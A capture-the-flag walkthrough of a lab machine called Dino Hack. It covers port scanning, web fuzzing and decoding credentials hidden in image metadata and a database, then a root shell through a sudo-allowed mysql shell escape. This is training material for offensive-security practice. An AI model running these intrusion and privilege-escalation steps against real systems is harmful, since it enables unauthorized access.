### 1. Reconnaissance

#### Port enumeration

We enumerate the target system looking for ports that let us in and for possible vulnerabilities.

```bash
sudo nmap -p- -Pn -n -T5 -sSV --disable-arp 172.18.0.2 -vvv -oN Scan
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-121643.png" style="max-width:100%; border-radius:8px;">

Nmap found 2 open ports on the target. We enumerate the scripts for those ports:

```bash
sudo nmap -p22,80 -Pn -n -T5 -sSVC --disable-arp -vvv -oN Scan 172.18.0.2
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-122040.png" style="max-width:100%; border-radius:8px;">

We don't find anything relevant on port 22, but the OS version stands out: **Debian 10**, an old version that may contain vulnerabilities.

#### Port 80 / HTTP enumeration

On port 80 we see an Apache server running a web page titled "Mundo de Dinosaurios" (Dinosaur World).

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-122458.png" style="max-width:100%; border-radius:8px;">

We are welcomed with information about the world of dinosaurs, the main character being the *Tyrannosaurus Rex*. The source code reveals nothing useful, so we fuzz directories:

```bash
ffuf -ic -c -w /usr/share/SecLists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt:FUZZ -u http://172.18.0.2/FUZZ -mc 200,301 -e all
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-122925.png" style="max-width:100%; border-radius:8px;">

We find three directories/files, two of which catch our attention. The `admin` directory is not accessible.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-123056.png" style="max-width:100%; border-radius:8px;">

Reviewing the `info` file, we find a message and a username.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-123154.png" style="max-width:100%; border-radius:8px;">

This hint confirms that `dino` is a user on the system.

### 2. Exploitation

In the images directory we find the *Tyrannosaurus Rex* image. We download it with `curl` or `wget`:

```bash
curl -O http://172.18.0.2/images/dino_hack.jpg
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-123524.png" style="max-width:100%; border-radius:8px;">

```bash
wget http://172.18.0.2/images/dino_hack.jpg
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-123634.png" style="max-width:100%; border-radius:8px;">

`exiftool` reveals a comment embedded in the image.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-123919.png" style="max-width:100%; border-radius:8px;">

It is hex-encoded. To decode it we use `xxd`:

```bash
echo '64696e6f6861636b656c6d656a6f720a' | xxd -r -p
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-124127.png" style="max-width:100%; border-radius:8px;">

With this credential we log in over SSH as the user `dino`.

### 3. Post-exploitation

#### System enumeration

Once inside the target system, we enumerate the machine looking for ways to escalate privileges. We find a hidden file that reveals a user named `Trex` and tells us to check the database; we find another hex-encoded string.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-125759.png" style="max-width:100%; border-radius:8px;">

We check whether the system is running MySQL.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-125959.png" style="max-width:100%; border-radius:8px;">

Indeed, the system is running MySQL. We decode the hex string:

```bash
echo '64696e6f3a25323756336c30633172253430707430725f32303235253231253237' | xxd -r -p
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-130313.png" style="max-width:100%; border-radius:8px;">

We obtain the database username and password, but the password is URL-encoded; we decode it:

```bash
echo '%27V3l0c1r%40pt0r_2025%21%27' | sed 's/%\([0-9A-Fa-f][0-9A-Fa-f]\)/\\x\1/g' | xargs -0 printf
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-130747.png" style="max-width:100%; border-radius:8px;">

We log into the database:

```bash
mysql -u user -p
```

Once inside, we check the current user's permissions:

```sql
SHOW GRANTS FOR CURRENT_USER();
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-130947.png" style="max-width:100%; border-radius:8px;">

We see that we have read permission on the `teropodos` database. We review its tables:

```sql
SHOW DATABASES;
USE teropodos;
SHOW TABLES;
SELECT * FROM <table_name>;
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-131535.png" style="max-width:100%; border-radius:8px;">

We see dinosaur names and base64-encoded descriptions. The most interesting is `id 3`, which is `Trex`; its description may be its password. We decode it:

```bash
echo 'NjMzMzRhNzg2MjMyNDY3MDY0NTg0ZTMxNjMzMjZiNGIwYQ==' | base64 -d
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-132458.png" style="max-width:100%; border-radius:8px;">

It is hex-encoded, so we decode it:

```bash
echo '63334a786232467064584e3163326b4b0a' | xxd -r -p
```

And again in base64:

```bash
echo 'c3Jxb2FpdXN1c2kK' | base64 -d
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-132706.png" style="max-width:100%; border-radius:8px;">

We find a meaningless string. After several attempts, it turns out to be a columnar transposition cipher; decrypting it yields the word `saurisquios` (a type of dinosaur).

```
s a u
r i s
q u i
o s
```

### 4. Privilege escalation

We try the password and indeed become the user `Trex`.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-133801.png" style="max-width:100%; border-radius:8px;">

Running `sudo -l` we see the user can run `mysql` as root. We abuse this to escalate to root.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-142815.png" style="max-width:100%; border-radius:8px;">

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-142944.png" style="max-width:100%; border-radius:8px;">

```
sudo mysql -e '! /bin/sh'
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-143137.png" style="max-width:100%; border-radius:8px;">

We obtain a shell as `root`, completing the Dino Hack machine.
